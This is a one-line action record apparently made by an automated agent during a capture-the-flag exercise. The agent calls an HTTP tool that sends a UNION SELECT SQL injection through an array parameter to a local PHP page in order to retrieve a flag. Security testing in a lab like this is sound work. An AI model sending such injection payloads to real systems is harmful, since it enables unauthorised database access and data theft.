# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, try SQL injection via array parameter in sku_product_detail.php using UNION SELECT to retrieve flag","directly_call_identifier":"test_sku_product_detail_array_sqli","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"id[]=1 UNION SELECT 1,2,3,4,5","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_product_detail.php"}}
```

